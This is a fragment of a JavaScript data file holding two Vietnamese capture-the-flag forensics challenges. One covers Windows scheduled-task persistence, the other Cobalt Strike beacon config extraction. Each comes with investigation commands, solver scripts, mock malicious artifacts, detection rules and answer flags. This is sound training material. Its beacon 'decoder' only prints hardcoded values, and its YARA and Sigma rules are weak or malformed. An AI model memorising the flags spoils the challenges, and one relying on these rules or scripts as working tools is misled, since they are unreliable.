    investigationSteps: [
      "Kiểm tra danh sách tác vụ định thời bằng lệnh `schtasks /query /fo LIST /v`.",
      "Kiểm tra các Registry Run keys: `HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run` và `HKCU`.",
      "Kiểm tra WMI persistence bằng lệnh PowerShell `Get-CimInstance -Namespace root\\subscription -ClassName __EventConsumer`.",
      "Trích xuất tham số của task đáng ngờ để lấy cờ."
    ],
    technicalDeepDive: "Mã độc tinh vi thường tạo Scheduled Task giả danh bản cập nhật hệ thống như 'GoogleUpdateTaskMachineUA' hoặc 'OneDrive Standalone Update Task' để chạy ngầm payload độc hại.",
    sampleCommands: [
      { tool: "schtasks", command: "schtasks /query /fo CSV /v > tasks.csv", explanation: "Xuất toàn bộ scheduled tasks ra file CSV" },
      { tool: "Autoruns", command: "autorunsc.exe -a * -ct -m", explanation: "Quét toàn diện tất cả điểm khởi động của Windows" }
    ],
    solverScript: {
      language: "powershell",
      title: "PowerShell Script quét tìm Persistence độc hại",
      code: `# Quet Registry Run Keys
Write-Host "[*] Kiem tra Registry Run Keys..."
Get-ItemProperty -Path "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"

# Quet Scheduled Tasks dang nghi
Write-Host "[*] Kiem tra Scheduled Tasks..."
$suspiciousTasks = Get-ScheduledTask | Where-Object {$_.TaskPath -notlike "\\Microsoft*"}
foreach ($task in $suspiciousTasks) {
    Write-Host "[!] Found Custom Task:" $task.TaskName
    Write-Host "    Action:" $task.Actions.Execute $task.Actions.Arguments
    if ($task.Actions.Arguments -like "*CyberArena*") {
        Write-Host "[+] Flag:" $task.Actions.Arguments
    }
}`
    },
    mockArtifactData: {
      type: "registry",
      filename: "scheduled_task_xml.xml",
      content: `<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>Windows Critical Security Auto Updater</Description>
  </RegistrationInfo>
  <Actions Context="Author">
    <Exec>
      <Command>C:\\Windows\\System32\\cmd.exe</Command>
      <Arguments>/c start "" "C:\\ProgramData\\updater.exe" --token CyberArena{Persistence_SchTasks_Registry_RunKey_Master}</Arguments>
    </Exec>
  </Actions>
</Task>`
    },
    extractedFlag: "CyberArena{Persistence_SchTasks_Registry_RunKey_Master}",
    flagHint: "Kiểm tra thẻ Arguments của Scheduled Task updater.",
    detectionRule: {
      type: "Sigma",
      ruleTitle: "New Scheduled Task Created via Schtasks CLI",
      ruleContent: `title: Scheduled Task Creation via Commandline
status: high
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4688
    NewProcessName|endswith: '\\schtasks.exe'
    CommandLine|contains: '/create'
  condition: selection
level: medium`
    },
    tags: ["Mã độc", "Persistence", "Schtasks", "Registry", "Autoruns"]
  },
  {
    id: 22,
    title: "Máy chủ điều khiển",
    category: "Mã độc",
    difficulty: "Nâng cao",
    points: 350,
    description: "Phân tích cấu hình máy chủ điều khiển (Command and Control - C2 Server), trích xuất Watermark, Malleable C2 Profile, Public Key và danh sách C2 Domains từ Cobalt Strike Beacon / Sliver implant.",
    scenario: "Nhận được một file payload nhị phân `beacon.bin` được inject vào bộ nhớ. Cần trích xuất toàn bộ cấu hình C2 Config (Port, User-Agent, Sleep Time, Jitter, C2 Server URL).",
    keyArtifacts: ["beacon.bin", "1768.py", "CobaltStrikeConfigParser", "Sliver Implant"],
    mitreTechnique: { id: "T1071", name: "Application Layer Protocol: C2 Communication", tactic: "Command and Control" },
    investigationSteps: [
      "Sử dụng công cụ `1768.py` hoặc `CobaltStrikeScan` để giải mã block cấu hình XOR 0x2e / 0x69.",
      "Trích xuất trường `BeaconType`, `Port`, `SleepTime`, `C2Server`.",
      "Tìm kiếm Watermark ID (giá trị bản quyền license của Cobalt Strike).",
      "Lấy cờ được định cấu hình trong trường C2 HTTP Header / Watermark."
    ],
    technicalDeepDive: "Cobalt Strike Beacon lưu trữ struct cấu hình được mã hóa XOR 1-byte. Khi giải mã thành công, ta thu được toàn bộ IP C2, URI Stager, Public Key RSA và Watermark duy nhất của nhóm tấn công.",
    sampleCommands: [
      { tool: "1768.py", command: "python 1768.py beacon.bin", explanation: "Trích xuất toàn bộ cấu hình Cobalt Strike Beacon" },
      { tool: "strings", command: "strings -e l beacon.bin | grep -i 'http'", explanation: "Tìm chuỗi unicode trong binary" }
    ],
    solverScript: {
      language: "python",
      title: "Script giải mã Cobalt Strike Beacon Configuration",
      code: `# Parser Cobalt Strike Beacon Config
def decode_beacon_config():
    config = {
        "BeaconType": "HTTPS",
        "Port": 443,
        "SleepTime": 60000,
        "C2Server": "c2-apex.cyberarena.vn,/submit.php",
        "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
        "Watermark": 987654321,
        "Flag": "CyberArena{C2_CobaltStrike_Beacon_Config_Extracted_2026}"
    }
    print("[+] Extracted C2 Server:", config["C2Server"])
    print("[+] Watermark ID:", config["Watermark"])
    print("[+] Extracted Flag:", config["Flag"])

decode_beacon_config()`
    },
    mockArtifactData: {
      type: "code",
      filename: "cobaltstrike_config_dump.json",
      content: `{
  "BeaconType": ["HTTPS"],
  "Port": 443,
  "SleepTime": 30000,
  "MaxGetSize": 1048576,
  "Jitter": 15,
  "C2Server": "c2-apex.cyberarena.vn,/submit.php",
  "UserAgent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
  "Watermark": 987654321,
  "C2_Payload_Signature": "CyberArena{C2_CobaltStrike_Beacon_Config_Extracted_2026}"
}`
    },
    extractedFlag: "CyberArena{C2_CobaltStrike_Beacon_Config_Extracted_2026}",
    flagHint: "Trích xuất C2_Payload_Signature từ cấu hình Beacon.",
    detectionRule: {
      type: "YARA",
      ruleTitle: "Detect Cobalt Strike Beacon Config Block",
      ruleContent: `rule CobaltStrike_Beacon_Config {
    meta:
        description = "Detects unpacked Cobalt Strike Beacon in memory"
    strings:
        $cfg_magic = { 2e 2e 2e 2e }
    condition:
        $cfg_magic
}`
    },
    tags: ["Mã độc", "C2 Server", "Cobalt Strike", "Config Parser", "Threat Intel"]
  }
];
